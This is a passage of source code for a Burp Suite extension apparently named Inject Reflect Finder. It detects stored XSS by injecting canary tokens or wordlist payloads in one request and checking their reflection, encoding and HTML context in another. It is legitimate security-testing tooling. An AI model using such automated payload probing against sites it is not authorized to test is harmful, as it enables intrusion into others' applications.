            self._fail("Could not read wordlist (%s)." % ex)
            return
        if not payloads:
            self._fail("Wordlist has no usable payloads: %s" % path)
            return
        self._custom_payloads = list(payloads)
        name = chooser.getSelectedFile().getName()
        self._custom_label = CUSTOM_WORDLIST_PREFIX + name
        self._payloads = list(payloads)
        self._set_custom_combo_item(self._custom_label)
        self._wordlist_label.setText("(%d payloads)" % len(payloads))
        self._wordlist_cb.setSelected(True)
        try:
            self._callbacks.saveExtensionSetting("irf.wordlist_path", path)
        except:
            pass
        self._set_status("loaded %d payloads from %s" % (len(payloads), path))

    def _reset_payloads(self, event):
        self._custom_payloads = None
        self._custom_label = None
        self._suppress_combo = True
        try:
            self._remove_custom_combo_items()
            self._wordlist_combo.setSelectedIndex(0)  # "All contexts"
        finally:
            self._suppress_combo = False
        self._recompute_payloads()
        try:
            self._callbacks.saveExtensionSetting("irf.wordlist_path", "")
        except:
            pass
        self._set_status("payloads reset to %d built-in defaults (all contexts)"
                         % len(self._payloads))

    def _on_clear_all(self, event):
        """Wipe both panels (URLs, editors, controller/sync state), the results
        table and its run data, and the persisted settings so nothing
        repopulates on the next load."""
        if self._running:
            self._set_status("busy - cancel the in-flight request before clearing")
            return

        def clear():
            empty = self._helpers.stringToBytes("")

            self._inj_url.setText(u"")
            self._inj_req_editor.setMessage(empty, True)
            self._inj_resp_editor.setMessage(empty, False)
            self._inj_ctrl.set_state(None, None, None)
            self._inj_last_url = u""
            self._inj_last_req_seen = u""

            self._refl_url.setText(u"")
            self._refl_req_editor.setMessage(empty, True)
            self._refl_resp_editor.setMessage(empty, False)
            self._refl_ctrl.set_state(None, None, None)
            self._refl_last_url = u""
            self._refl_last_req_seen = u""

            self._runs = []
            self._table_model.setRowCount(0)
            # Forget reported sinks so a fresh run can report them again.
            self._issue_keys = set()

            self._last_inj_send_str = u""

            self._clear_saved_settings()
            self._set_status("cleared all requests, responses, results and "
                             "saved cache")

        run_later(clear)

    def _clear_saved_settings(self):
        """Remove the persisted URL/request cache (best-effort)."""
        try:
            cb = self._callbacks
            for key in ("irf.inj_url", "irf.refl_url",
                        "irf.inj_req", "irf.refl_req"):
                cb.saveExtensionSetting(key, "")
        except:
            pass

    def _read_wordlist(self, path):
        f = open(path, "r")
        try:
            data = f.read()
        finally:
            f.close()
        try:
            data = data.decode("utf-8")
        except:
            try:
                data = data.decode("latin-1")
            except:
                pass
        payloads = []
        for line in data.splitlines():
            stripped = line.strip()
            if not stripped or stripped.startswith("#"):
                continue
            payloads.append(line)
        return payloads

    def _on_send_click(self, event):
        if self._running:
            self._cancelled = True
            self._set_status("cancelling after current request...")
            return
        # Read all UI state on the EDT (Swing/Burp editors are not safe to read
        # off the EDT) and hand snapshots to the background worker.
        inj_req = self._inj_req_editor.getMessage()
        refl_req = self._refl_req_editor.getMessage()
        inj_url = self._inj_url.getText().strip()
        refl_url = self._refl_url.getText().strip()
        delay_ms = int(self._delay_spinner.getValue())
        retries = max(1, int(self._retry_spinner.getValue()))
        use_wordlist = self._wordlist_cb.isSelected()
        payloads = list(self._payloads)
        stop_first = self._stop_first_cb.isSelected()
        smart_probe = self._smart_probe_cb.isSelected()
        self._running = True
        self._cancelled = False
        self._send_btn.setText("Cancel")
        worker = threading.Thread(target=lambda: self._run_sequence(
            inj_req, refl_req, inj_url, refl_url, delay_ms, retries,
            use_wordlist, payloads, stop_first, smart_probe))
        worker.setDaemon(True)
        worker.start()

    def _on_inject_click(self, event):
        inj_req = self._inj_req_editor.getMessage()
        inj_url = self._inj_url.getText().strip()
        self._start_worker(lambda: self._send_injection_only(inj_req, inj_url))

    def _on_reflect_click(self, event):
        refl_req = self._refl_req_editor.getMessage()
        refl_url = self._refl_url.getText().strip()
        inj_req = self._inj_req_editor.getMessage()
        inj_url = self._inj_url.getText().strip()
        retries = max(1, int(self._retry_spinner.getValue()))
        delay_ms = int(self._delay_spinner.getValue())
        self._start_worker(lambda: self._send_reflection_only(
            refl_req, refl_url, retries, delay_ms, inj_req, inj_url))

    def _start_worker(self, target):
        if self._running:
            self._set_status("busy - a request is already in flight")
            return
        self._running = True
        self._cancelled = False
        worker = threading.Thread(target=target)
        worker.setDaemon(True)
        worker.start()

    def _on_row_double_click(self):
        row = self._table.getSelectedRow()
        if row < 0 or row >= len(self._runs):
            return
        run = self._runs[row]

        def reload_run():
            empty = self._helpers.stringToBytes("")
            self._inj_url.setText(run["inj_url"])
            self._inj_last_url = run["inj_url"]
            self._refl_last_url = run["refl_url"]
            self._mark_req_seen("inj", run["inj_req"])
            self._mark_req_seen("refl", run["refl_req"])
            self._inj_req_editor.setMessage(
                run["inj_req"] if run["inj_req"] else empty, True)
            self._inj_resp_editor.setMessage(
                run["inj_resp"] if run["inj_resp"] else empty, False)
            self._inj_ctrl.set_state(run["inj_service"], run["inj_req"],
                                     run["inj_resp"])
            self._refl_url.setText(run["refl_url"])
            self._refl_req_editor.setMessage(
                run["refl_req"] if run["refl_req"] else empty, True)
            self._refl_resp_editor.setMessage(
                run["refl_resp"] if run["refl_resp"] else empty, False)
            self._refl_ctrl.set_state(run["refl_service"], run["refl_req"],
                                      run["refl_resp"])
            self._current_token = run["token"]
            self._token_field.setText(run["token"])
            self._set_status("reloaded run from %s" % run["time"])

        run_later(reload_run)

    def _run_sequence(self, inj_req, refl_req, inj_url, refl_url, delay_ms,
                      retries, use_wordlist=False, payloads=None,
                      stop_first=False, smart_probe=False):
        """Injection first, then (after the optional delay) the reflection,
        then analysis for the canary. With the wordlist on this loops one
        injection per (deduplicated) payload; stop_first exits on the first
        confirmed reflection."""
        try:
            # Derive a missing URL from its request (and vice-versa). Either
            # slot lacking both a URL and a request is a hard error.
            try:
                inj_url, inj_req = self._prepare_target(
                    inj_req, inj_url, "inj", "Injection")
                refl_url, refl_req = self._prepare_target(
                    refl_req, refl_url, "refl", "Reflection")
            except ValueError as ex:
                self._fail(str(ex))
                return

            self._save_settings(inj_url, inj_req, refl_url, refl_req)

            # Decide the payload set. Wordlist mode needs an injection marker.
            if use_wordlist and payloads:
                inj_preview = u"" + self._helpers.bytesToString(inj_req)
                if not any(ph in inj_preview for ph in PLACEHOLDERS):
                    self._fail(u"Payload wordlist mode needs an injection "
                               u"position: click 'Add \u00a7CANARY\u00a7' (or "
                               u"type \u00a7CANARY\u00a7 / {{CANARY}}) in the "
                               u"injection request to mark where each payload "
                               u"goes.")
                    return
                # Dedupe so the same request is never sent twice.
                run_payloads = _dedupe_payloads(payloads)

                # Optionally fingerprint the injection point and drop payloads
                # whose required characters don't survive there.
                if smart_probe and len(run_payloads) > 1:
                    survived = self._smart_probe(inj_req, inj_url, refl_req,
                                                 refl_url, retries, delay_ms)
                    if self._cancelled:
                        self._set_status("cancelled during smart probe")
                        return
                    if survived is not None:
                        before = len(run_payloads)
                        pruned = [p for p in run_payloads
                                  if self._payload_feasible(p, survived)]
                        # Never prune to nothing (would hide real bugs).
                        if pruned:
                            run_payloads = pruned
                        chars = u"".join(sorted(survived)) or u"none"
                        self._set_status(
                            u"smart probe: surviving chars [%s] - %d -> %d "
                            u"payloads" % (chars, before, len(run_payloads)))
            else:
                run_payloads = [None]

            total = len(run_payloads)
            found = 0
            last_verdict = "no payloads"

            for index, payload in enumerate(run_payloads):
                if self._cancelled:
                    self._set_status("cancelled (%d/%d payloads sent)"
                                     % (index, total))
                    return

                if total > 1:
                    self._set_status("payload %d/%d ..." % (index + 1, total))

                # Injection first, then (after any delay) the reflection.
                try:
                    inj = self._perform_injection(inj_req, inj_url, payload)
                except Exception as ex:
                    self._fail("Injection request failed (%s)." % ex)
                    return

                if self._cancelled:
                    self._set_status("cancelled after injection (%d/%d)"
                                     % (index + 1, total))
                    return

                if delay_ms > 0:
                    time.sleep(delay_ms / 1000.0)

                try:
                    refl = self._perform_reflection(refl_req, refl_url,
                                                    inj["token"], retries,
                                                    delay_ms)
                except Exception as ex:
                    self._fail("Reflection request failed (%s)." % ex)
                    return

                verdict, encoding, context = self._classify(
                    inj["send_str"], refl["resp"], inj["token"])
                if encoding not in ("none", None):
                    found += 1
                last_verdict = verdict

                stamp = time.strftime("%H:%M:%S")
                run = {
                    "time": stamp, "token": inj["token"],
                    "payload": payload,
                    "inj_url": inj_url, "refl_url": refl_url,
                    "inj_service": inj["service"],
                    "refl_service": refl["service"],
                    "inj_req": inj["send_bytes"], "inj_resp": inj["resp"],
                    "refl_req": refl_req, "refl_resp": refl["resp"],
                }
                row = [stamp, inj["token"], self._payload_label(payload),
                       inj["status"], refl["status"], verdict, context]
                self._append_row(run, row)
                self._maybe_report_issue(inj["token"], inj_url, refl_url,
                                         refl["service"], refl.get("rr"),
                                         inj.get("rr"), verdict, encoding,
                                         context, payload)

                # Early-exit: stop firing the rest of the wordlist once a
                # reflection is confirmed, if the user opted in.
                if stop_first and encoding not in ("none", None):
                    self._set_status("stopped on first hit: %s (%d/%d sent)"
                                     % (verdict, index + 1, total))
                    return

            if total > 1:
                self._set_status("done: %d payload(s), %d reflection(s) found"
                                 % (total, found))
            else:
                self._set_status("done: %s" % last_verdict)

        except Exception as ex:
            self._fail("Unexpected error: %s" % ex)
        finally:
            self._running = False
            self._cancelled = False
            run_later(lambda: self._send_btn.setText("Send sequence"))

    def _send_injection_only(self, inj_req, inj_url):
        try:
            try:
                inj_url, inj_req = self._prepare_target(
                    inj_req, inj_url, "inj", "Injection")
            except ValueError as ex:
                self._fail(str(ex))
                return
            try:
                inj = self._perform_injection(inj_req, inj_url)
            except Exception as ex:
                self._fail("Injection request failed (%s)." % ex)
                return
            self._set_status("injection sent (HTTP %s, canary %s)"
                             % (inj["status"], inj["token"]))
        except Exception as ex:
            self._fail("Unexpected error: %s" % ex)
        finally:
            self._running = False
            self._cancelled = False

    def _send_reflection_only(self, refl_req, refl_url, retries, delay_ms,
                              inj_req, inj_url):
        try:
            try:
                refl_url, refl_req = self._prepare_target(
                    refl_req, refl_url, "refl", "Reflection")
            except ValueError as ex:
                self._fail(str(ex))
                return
            token = self._current_token
            try:
                refl = self._perform_reflection(refl_req, refl_url, token,
                                                retries, delay_ms)
            except Exception as ex:
                self._fail("Reflection request failed (%s)." % ex)
                return
            verdict, encoding, context = self._classify(
                self._last_inj_send_str, refl["resp"], token)
            stamp = time.strftime("%H:%M:%S")
            run = {
                "time": stamp, "token": token, "payload": None,
                "inj_url": inj_url, "refl_url": refl_url,
                "inj_service": None, "refl_service": refl["service"],
                "inj_req": inj_req, "inj_resp": None,
                "refl_req": refl_req, "refl_resp": refl["resp"],
            }
            row = [stamp, token, "(canary)", "-", refl["status"], verdict,
                   context]
            self._append_row(run, row)
            self._maybe_report_issue(token, inj_url, refl_url, refl["service"],
                                     refl.get("rr"), None, verdict, encoding,
                                     context, None)
            self._set_status("reflection sent: %s" % verdict)
        except Exception as ex:
            self._fail("Unexpected error: %s" % ex)
        finally:
            self._running = False
            self._cancelled = False

    def _prepare_target(self, req, url, slot, label):
        """Resolve a slot's URL and request bytes, deriving one from the other.

        Returns (url, req). Raises ValueError (with a user-facing message) when
        the slot has neither a usable URL nor a request."""
        url = self._ensure_url(req, url, slot)
        if not url:
            raise ValueError("%s slot is empty - provide a URL or a request "
                             "(with a Host header)." % label)
        try:
            req = self._resolve_request(req, url, slot)
        except Exception as ex:
            raise ValueError("%s request is empty and URL is unusable (%s)."
                             % (label, ex))
        return url, req

    def _status_of(self, resp):
        """HTTP status code of a response as a string, or '-' when absent."""
        if resp is None:
            return "-"
        return str(self._helpers.analyzeResponse(resp).getStatusCode())

    def _resolve_request(self, req_bytes, url_str, slot):
        """Return usable request bytes; build a minimal GET from the URL field
        when the editor is empty (and reflect that back into the editor)."""
        if req_bytes is not None and len(req_bytes) != 0:
            return req_bytes
        req_bytes = self._build_request_from_url(url_str)
        built = req_bytes
        self._mark_req_seen(slot, built)
        if slot == "inj":
            run_later(lambda: self._inj_req_editor.setMessage(built, True))
            self._set_status("injection editor was empty - built GET from URL")
        else:
            run_later(lambda: self._refl_req_editor.setMessage(built, True))
            self._set_status("reflection editor was empty - built GET from URL")
        return req_bytes

    def _perform_injection(self, inj_req, inj_url, payload=None):
        inj_service = self._service_from_url(inj_url)
        inj_str = u"" + self._helpers.bytesToString(inj_req)
        token, mode, send_str = self._prepare_injection(inj_str, payload)
        self._current_token = token
        run_later(lambda: self._token_field.setText(token))

        # Always recompute Content-Length so editing the body (or substituting
        # the canary) automatically produces a correct request.
        send_bytes = self._recompute_content_length(
            self._helpers.stringToBytes(send_str))
        send_str = u"" + self._helpers.bytesToString(send_bytes)

        self._set_status("running: sending injection (%s mode)..." % mode)
        inj_rr = self._callbacks.makeHttpRequest(inj_service, send_bytes)
        inj_resp = inj_rr.getResponse()
        inj_status = self._status_of(inj_resp)
        self._inj_ctrl.set_state(inj_service, send_bytes, inj_resp)
        self._last_inj_send_str = send_str
        captured = inj_resp
        run_later(lambda: self._inj_resp_editor.setMessage(
            captured if captured else self._helpers.stringToBytes(""), False))
        self._refresh_url_field("inj", inj_service, send_bytes)
        return {"token": token, "mode": mode, "send_str": send_str,
                "send_bytes": send_bytes, "service": inj_service,
                "resp": inj_resp, "status": inj_status, "rr": inj_rr}

    def _perform_reflection(self, refl_req, refl_url, token, retries, delay_ms):
        refl_service = self._service_from_url(refl_url)
        refl_req = self._recompute_content_length(refl_req)
        refl_resp = None
        refl_rr = None
        for attempt in range(retries):
            if self._cancelled:
                break
            self._set_status("running: fetching reflection (attempt %d/%d)..."
                             % (attempt + 1, retries))
            refl_rr = self._callbacks.makeHttpRequest(refl_service, refl_req)
            refl_resp = refl_rr.getResponse()
            if refl_resp is not None and self._token_present(refl_resp, token):
                break
            if attempt < retries - 1 and delay_ms > 0:
                time.sleep(delay_ms / 1000.0)

        refl_status = self._status_of(refl_resp)
        self._refl_ctrl.set_state(refl_service, refl_req, refl_resp)
        captured = refl_resp
        run_later(lambda: self._refl_resp_editor.setMessage(
            captured if captured else self._helpers.stringToBytes(""), False))
        self._refresh_url_field("refl", refl_service, refl_req)
        # Persist into the Target site map (saved + passively scanned).
        self._add_to_sitemap(refl_rr)
        return {"service": refl_service, "resp": refl_resp,
                "status": refl_status, "rr": refl_rr}

    def _smart_probe(self, inj_req, inj_url, refl_req, refl_url, retries,
                     delay_ms):
        """Send ONE fingerprint injection carrying special characters (each
        tagged with a sentinel), fetch the reflection, and return the set of
        characters that survived verbatim. Returns None when inconclusive (no
        marker / token never reflected) so the caller keeps the full set."""
        tests = [(u"a", u"<"), (u"b", u">"), (u"c", u'"'), (u"d", u"'"),
                 (u"e", u"`"), (u"f", u"("), (u"g", u")"), (u"h", u"/"),
                 (u"i", u";"), (u"j", u"=")]
        token = self._gen_token()
        probe = u"".join(token + letter + ch for letter, ch in tests)
        probe += token + u"z"  # trailing sentinel bounds the final test char

        inj_str = u"" + self._helpers.bytesToString(inj_req)
        probe_req, placed = self._apply_marker_value(inj_str, probe)
        if not placed:
            return None

        self._set_status("smart probe: fingerprinting injection point...")
        try:
            inj_service = self._service_from_url(inj_url)
            send_bytes = self._recompute_content_length(
                self._helpers.stringToBytes(probe_req))
            self._callbacks.makeHttpRequest(inj_service, send_bytes)
        except:
            return None
        if self._cancelled:
            return None
        if delay_ms > 0:
            time.sleep(delay_ms / 1000.0)

        try:
            refl = self._perform_reflection(refl_req, refl_url, token, retries,
                                            delay_ms)
            resp = refl.get("resp")
            body = u"" + self._helpers.bytesToString(resp) if resp else u""
        except:
            return None
        if not body or body.find(token) == -1:
            return None  # nothing reflected -> can't judge; keep everything

        survived = set()
        for letter, ch in tests:
            sentinel = token + letter
            pos = body.find(sentinel)
            if pos >= 0:
                nxt = body[pos + len(sentinel):pos + len(sentinel) + 1]
                if nxt == ch:
                    survived.add(ch)
        return survived

    def _apply_marker_value(self, inj_str, value):
        """Replace every injection marker (all §CANARY§/§PAYLOAD§ aliases) with
        value. Returns (new_str, placed)."""
        placed = any(slot in inj_str for slot in PLACEHOLDERS)
        out = inj_str
        for slot in PLACEHOLDERS:
            out = out.replace(slot, value)
        return out, placed

    def _payload_required_chars(self, payload):
        """Special characters a payload MUST get through verbatim to stand any
        chance of firing. Conservative: unknown/plain -> empty (always kept)."""
        if not payload:
            return set()
        req = set()
        if u"<" in payload:
            req.add(u"<")
        if u">" in payload:
            req.add(u">")
        head = payload.lstrip()[:1]
        if head == u'"':
            req.add(u'"')
        elif head == u"'":
            req.add(u"'")
        if u"`" in payload:
            req.add(u"`")
        return req

    def _payload_feasible(self, payload, survived):
        for ch in self._payload_required_chars(payload):
            if ch not in survived:
                return False
        return True

    def _gen_token(self):
        alphabet = string.ascii_letters + string.digits
        return "cx" + "".join(random.choice(alphabet) for _ in range(8))

    def _prepare_injection(self, inj_str, payload=None):
        """Return (token, mode, send_str) for a §CANARY§/§PAYLOAD§ marker.

        payload mode (wordlist on): the filled payload (carrying a fresh token)
        replaces the marker. auto-insert (wordlist off, marker present): a bare
        fresh token replaces the marker. literal (no marker): reuse the current
        token and search the reflection for it as-is.
        """
        if payload is not None:
            token = self._gen_token()
            filled = self._fill_payload(payload, token)
            send_str = inj_str
            placed = False
            # Prefer the dedicated §PAYLOAD§ position for the payload.
            for slot in PAYLOAD_SLOTS:
                if slot in send_str:
                    send_str = send_str.replace(slot, filled)
                    placed = True
            # Backward compat: no §PAYLOAD§ marker -> use §CANARY§ for the payload.
            if not placed:
                for slot in CANARY_SLOTS:
                    if slot in send_str:
                        send_str = send_str.replace(slot, filled)
                        placed = True
                        break
            # Any remaining §CANARY§ positions become the bare correlation token.
            for slot in CANARY_SLOTS:
                send_str = send_str.replace(slot, token)
            if not placed:
                # No marker at all: append so the token still surfaces.
                send_str = inj_str + filled
            return token, "payload", send_str

        # Wordlist off: bare token at any marker (§CANARY§ or §PAYLOAD§).
        for slot in PLACEHOLDERS:
            if slot in inj_str:
                token = self._gen_token()
                send_str = inj_str
                for s in PLACEHOLDERS:
                    send_str = send_str.replace(s, token)
                return token, "auto-insert", send_str
        return self._current_token, "literal", inj_str

    def _fill_payload(self, payload, token):
        for marker in PAYLOAD_MARKERS:
            if marker in payload:
                return payload.replace(marker, token)
        return payload + token

    def _payload_label(self, payload):
        if payload is None:
            return "(canary)"
        flat = u" ".join(payload.split())
        return flat if len(flat) <= 60 else flat[:57] + "..."

    def _recompute_content_length(self, req_bytes):
        """Rebuild the request so Content-Length matches the current body.
        Bodyless requests with no Content-Length header go out untouched."""
        try:
            info = self._helpers.analyzeRequest(req_bytes)
            headers = info.getHeaders()
            body_offset = info.getBodyOffset()
            full = u"" + self._helpers.bytesToString(req_bytes)
            body_str = full[body_offset:]
            has_cl = False
            for h in headers:
                if h.lower().startswith("content-length:"):
                    has_cl = True
                    break
            if len(body_str) == 0 and not has_cl:
                return req_bytes
            body = self._helpers.stringToBytes(body_str)
            return self._helpers.buildHttpMessage(headers, body)
        except:
            return req_bytes

    def _token_present(self, resp_bytes, token):
        try:
            return token in (u"" + self._helpers.bytesToString(resp_bytes))
        except:
            return False

    def _classify(self, inj_send_str, refl_resp, token):
        if refl_resp is None:
            return ("Not reflected (no response)", "none", "-")
        info = self._helpers.analyzeResponse(refl_resp)
        body_offset = info.getBodyOffset()
        full = u"" + self._helpers.bytesToString(refl_resp)
        body = full[body_offset:]
        pos = body.find(token)
        if pos == -1:
            if full[:body_offset].find(token) != -1:
                return ("Reflection found (header)", "raw", "response header")
            return ("Not reflected", "none", "-")
        context = self._detect_context(body, pos)
        encoding = self._detect_encoding(inj_send_str, body, pos, token)
        verdict = self._verdict(encoding, context)
        return (verdict, encoding, context)

    # Encoding class -> (severity, confidence). Default covers plain/token-only.
    _SEVERITY = {
        "raw": ("High", "Firm"),
        "partially-encoded": ("Low", "Firm"),
        "modified": ("Low", "Tentative"),
        "html-encoded": ("Information", "Firm"),
    }

    def _issue_severity(self, encoding):
        return self._SEVERITY.get(encoding, ("Information", "Tentative"))

    def _issue_key(self, refl_url, context, encoding):
        """De-dup identity of a finding: same sink (reflection URL path + query
        keys, ignoring values), context and encoding class. The random token is
        deliberately excluded so repeated payloads don't look like new issues."""
        base = refl_url or u"-"
        try:
            u = self._coerce_url(refl_url)
            if u is not None:
                path = u.getPath() or u"/"
                query = u.getQuery()
                keys = u""
                if query:
                    parts = []
                    for kv in query.split(u"&"):
                        parts.append(kv.split(u"=", 1)[0])
                    keys = u",".join(sorted(parts))
                base = u"%s://%s%s?%s" % (u.getProtocol(), u.getHost(), path,
                                          keys)
        except:
            base = refl_url or u"-"
        return u"%s|%s|%s" % (base, context, encoding)

    def _maybe_report_issue(self, token, inj_url, refl_url, refl_service,
                            refl_rr, inj_rr, verdict, encoding, context,
                            payload=None):
        """Raise a Burp Scanner issue for a confirmed reflection, de-duplicated
        per sink (URL + context + encoding) so the Issues list stays
        one-row-per-vulnerability."""
        try:
            if not self._report_cb.isSelected():
                return
            if encoding in ("none", None) or refl_rr is None:
                return
            key = self._issue_key(refl_url, context, encoding)
            if key in self._issue_keys:
                self._set_status("reflection already reported for this sink "
                                 "(%s) - skipping duplicate issue" % context)
                return
            self._issue_keys.add(key)
            # Highlight the canary in the reflection response for the issue view.
            marked_refl = refl_rr
            try:
                response = refl_rr.getResponse()
                if response is not None:
                    needle = self._helpers.stringToBytes(token)
                    start = self._helpers.indexOf(response, needle, True, 0,
                                                  len(response))
                    if start >= 0:
                        markers = ArrayList()
                        markers.add(jarray.array([start, start + len(token)],
                                                 'i'))
                        marked_refl = self._callbacks.applyMarkers(
                            refl_rr, None, markers)
            except:
                marked_refl = refl_rr
            msg_list = []
            if inj_rr is not None:
                msg_list.append(inj_rr)
            msg_list.append(marked_refl)
            messages = jarray.array(msg_list, IHttpRequestResponse)
            try:
                url = self._helpers.analyzeRequest(
                    refl_service, refl_rr.getRequest()).getUrl()
            except:
                url = self._coerce_url(refl_url)
            severity, confidence = self._issue_severity(encoding)
            esc = self._html_encode
            # The canary is what we track; the payload (if any) is the vehicle.
            if payload:
                title = ("Reflected XSS payload confirmed via canary (%s)"
                         % context)
                vehicle_line = ("<b>Injected payload:</b> <code>%s</code><br>"
                                % esc(payload))
            else:
                title = "Reflected input confirmed via canary (%s)" % context
                vehicle_line = ("<b>Injected value:</b> bare canary token (no "
                                "attack vector)<br>")
            detail = (
                "The Inject Reflect Finder canary <b>%s</b>, planted via the "
                "injection request, was found in the reflection response - "
                "confirming that input submitted in one request is rendered in "
                "another (stored/persistent reflection).<br><br>"
                "%s"
                "<b>Verdict:</b> %s<br>"
                "<b>Encoding:</b> %s<br>"
                "<b>Context:</b> %s<br>"
                "<b>Injection target:</b> %s<br>"
                "<b>Reflection target:</b> %s<br><br>"
                "<i>Findings are de-duplicated per sink; other payloads may also "
                "reflect here.</i>"
                % (esc(token), vehicle_line, esc(verdict), esc(encoding),
                   esc(context), esc(inj_url or "-"), esc(refl_url or "-")))
            background = (
                "A value submitted in one request is later reflected in the "
                "response to a different request - i.e. the application stored "
                "and rendered it. Without context-aware output encoding this can "
                "lead to stored (persistent) XSS. Unencoded reflections are the "
                "most likely to be exploitable; HTML-encoded ones are usually "
                "neutralised in an HTML body but may still matter in attribute, "
                "script or URL contexts.")
            remediation = (
                "Apply context-aware output encoding when rendering stored user "
                "input, validate input server-side, and consider a Content "
                "Security Policy as defense-in-depth.")

            issue = _ReflectionIssue(
                url, refl_service, messages,
                "%s [Inject Reflect Finder]" % title,
                severity, confidence, detail, background, remediation)
            self._callbacks.addScanIssue(issue)
            self._set_status("issue added to Target -> Issues (%s)" % severity)
        except Exception as ex:
            self._set_status("could not add scan issue (%s)" % ex)

    def _detect_context(self, body, idx):
        before = body[:idx]

        script_open = before.rfind("<script")
        script_close = before.rfind("</script")
        if script_open != -1 and script_open > script_close:
            return "script block"
        comment_open = before.rfind("<!--")
        comment_close = before.rfind("-->")
        if comment_open != -1 and comment_open > comment_close:
            return "HTML comment"
        last_lt = before.rfind("<")
        last_gt = before.rfind(">")
        if last_lt != -1 and last_lt > last_gt:
            seg = before[last_lt:]
            low = seg.lower()
            urlish = ("href" in low or "src" in low or "action" in low
                      or "formaction" in low)
            dq = seg.count('"')
            sq = seg.count("'")
            if dq % 2 == 1:
                base = "attribute (double-quoted)"
            elif sq % 2 == 1:
                base = "attribute (single-quoted)"
            else:
                base = "attribute (unquoted)"
            if urlish:
                base += " / URL"
            return base
        return "HTML text"

    def _detect_encoding(self, inj_send_str, body, pos, token):
        ipos = inj_send_str.find(token)
        if ipos == -1:
            return "plain"
        window = 24
        pre = inj_send_str[max(0, ipos - window):ipos]
        post = inj_send_str[ipos + len(token):ipos + len(token) + window]
        specials = [c for c in set(pre + post) if c in u'<>"\'&']
        if not specials:
            return "plain"
        raw_sig = pre + token + post
        enc_sig = self._html_encode(pre) + token + self._html_encode(post)
        if raw_sig in body:
            return "raw"
        if enc_sig != raw_sig and enc_sig in body:
            return "html-encoded"
        # Fall back to per-character inspection of the reflected neighbourhood.
        refl_window = body[max(0, pos - 60):pos + len(token) + 60]
        entities = {
            "<": ["&lt;"],
            ">": ["&gt;"],
            '"': ["&quot;", "&#34;", "&#x22;"],
            "'": ["&#x27;", "&#39;", "&apos;"],
            "&": ["&amp;"],
        }
        raw_hits = 0
        enc_hits = 0
        for c in specials:
            if c in refl_window:
                raw_hits += 1
            if any(e in refl_window for e in entities[c]):
                enc_hits += 1
        if raw_hits and not enc_hits:
            return "raw"
        if enc_hits and not raw_hits:
            return "html-encoded"
        if enc_hits and raw_hits:
            return "partially-encoded"
        return "modified"

    def _html_encode(self, s):
        return (s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
                .replace('"', "&quot;").replace("'", "&#x27;"))

    # Encoding class -> verdict template ("%s" is filled with the context).
    _VERDICTS = {
        "raw": "Reflection found (unencoded, %s)",
        "plain": "Reflection found (token only, %s)",
        "html-encoded": "Reflection found but encoded (HTML-encoded, %s)",
        "partially-encoded": "Reflection found, partially encoded (%s)",
    }

    def _verdict(self, encoding, context):
        return self._VERDICTS.get(
            encoding, "Reflection found, modified (%s)") % context

    def _service_from_url(self, url_str):
        url = self._coerce_url(url_str)
        protocol = url.getProtocol()
        host = url.getHost()
        if host is None or host == "":
            raise ValueError("no host")
        port = url.getPort()
        if port == -1:
            port = url.getDefaultPort()
        if port == -1:
            port = 443 if protocol.lower() == "https" else 80
        is_https = (protocol.lower() == "https")
        return self._helpers.buildHttpService(host, port, is_https)

    def _coerce_url(self, url_str):
        """Be lenient: accept host[:port][/path] without a scheme."""
        if not url_str:
            raise ValueError("empty URL")
        url_str = url_str.strip()
        if "://" not in url_str:
            # Guess https when port 443 is given, otherwise http.
            scheme = "https" if url_str.split("/")[0].endswith(":443") else "http"
            url_str = scheme + "://" + url_str
        return URL(url_str)

    def _build_request_from_url(self, url_str):
        url = self._coerce_url(url_str)
        host = url.getHost()
        if host is None or host == "":
            raise ValueError("no host")
        request = ("GET %s HTTP/1.1\r\nHost: %s\r\n"
                   "Accept: */*\r\nConnection: close\r\n\r\n"
                   % (self._url_path(url), self._host_header(url)))
        return self._helpers.stringToBytes(request)

    def _url_path(self, url):
        path = url.getPath()
        if not path:
            path = "/"
        query = url.getQuery()
        if query:
            path = path + "?" + query
        return path

    def _host_header(self, url):
        host = url.getHost()
        port = url.getPort()
        proto = url.getProtocol().lower()
        default = 443 if proto == "https" else 80
        if port != -1 and port != default:
            return "%s:%d" % (host, port)
        return host

    def _sync_url_to_request(self, slot):
        """Committing the URL field rewrites the request line + Host header to
        match it. Runs on the EDT (invoked from focus/action events)."""
        if slot == "inj":
            url_field, req_editor = self._inj_url, self._inj_req_editor
            last = self._inj_last_url
        else:
            url_field, req_editor = self._refl_url, self._refl_req_editor
            last = self._refl_last_url
        url_str = url_field.getText().strip()
        if url_str == (last or u"").strip():
            return  # unchanged - don't clobber manual request edits
        if slot == "inj":
            self._inj_last_url = url_str
        else:
            self._refl_last_url = url_str
        if not url_str:
            return
        try:
            url = self._coerce_url(url_str)
        except:
            return
        try:
            req = req_editor.getMessage()
            if req is None or len(req) == 0:
                new_req = self._build_request_from_url(url_str)
            else:
                new_req = self._apply_url_to_request(req, url)
            if new_req is not None:
                # Mark as seen first so the poller won't re-derive the URL from
                # this request and overwrite the scheme the user just typed.
                self._mark_req_seen(slot, new_req)
                req_editor.setMessage(new_req, True)
                self._set_status("%s request updated to match URL"
                                 % ("injection" if slot == "inj" else "reflection"))
        except:
            pass

    def _apply_url_to_request(self, req_bytes, url):
        info = self._helpers.analyzeRequest(req_bytes)
        headers = list(info.getHeaders())
        if not headers:
            return None
        parts = headers[0].split(" ")
        if len(parts) >= 3:
            headers[0] = "%s %s %s" % (parts[0], self._url_path(url), parts[-1])
        host_val = self._host_header(url)
        replaced = False
        for i in range(len(headers)):
            if headers[i].lower().startswith("host:"):
                headers[i] = "Host: " + host_val
                replaced = True
                break
        if not replaced:
            headers.insert(1, "Host: " + host_val)
        full = u"" + self._helpers.bytesToString(req_bytes)
        body = self._helpers.stringToBytes(full[info.getBodyOffset():])
        return self._helpers.buildHttpMessage(headers, body)

    def _refresh_url_field(self, slot, service, sent_req):
        """After a send, mirror the request's host+path back into the URL field
        so it always reflects what was actually sent."""
        try:
            url = self._helpers.analyzeRequest(service, sent_req).getUrl().toString()
        except:
            return
        self._set_url_field(slot, url)

    def _set_url_field(self, slot, url):
        def update():
            if slot == "inj":
                self._inj_url.setText(url)
                self._inj_last_url = url
            else:
                self._refl_url.setText(url)
                self._refl_last_url = url
        run_later(update)

    def _mark_req_seen(self, slot, req_bytes):
        """Record request content as already-seen so the poller ignores this
        programmatic change and won't re-derive (and clobber) the URL scheme."""
        try:
            seen = u"" + self._helpers.bytesToString(req_bytes) if req_bytes else u""
        except:
            seen = u""
        if slot == "inj":
            self._inj_last_req_seen = seen
        else:
